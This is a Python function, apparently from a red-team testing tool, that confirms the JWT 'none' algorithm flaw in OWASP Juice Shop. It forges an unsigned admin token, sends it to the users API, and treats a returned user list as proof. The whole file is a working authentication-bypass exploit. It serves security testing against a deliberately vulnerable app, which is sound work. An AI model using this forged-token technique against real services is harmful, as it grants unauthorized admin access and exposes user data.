import base64
import json

from redteam.transport.client import TransportClient


def _b64url_encode(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def verify_jwt_none_algorithm(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms the JWT 'none' algorithm vulnerability only when a forged,
    UNSIGNED token (no secret knowledge required) claiming admin identity
    is accepted by a protected endpoint — never on a 200 at login time,
    since this attack needs no valid login at all.
    """
    client = TransportClient(run_id)

    header = {"alg": "none", "typ": "JWT"}
    payload = {
        "data": {
            "id": 1,
            "email": "admin@juice-sh.op",
            "role": "admin",
        }
    }
    forged_token = f"{_b64url_encode(header)}.{_b64url_encode(payload)}."

    resp = client.request(
        "GET", f"{base_url}/api/Users/",
        headers={"Authorization": f"Bearer {forged_token}"},
    )

    body = resp.text
    confirmed = (
        resp.status_code == 200
        and '"data"' in body
        and body.count('"email"') > 1  # got the full user list, not rejected
    )

    client.close()
    return {
        "confirmed": confirmed,
        "forged_token": forged_token,
        "status_code": resp.status_code,
        "body_preview": body[:300],
    }
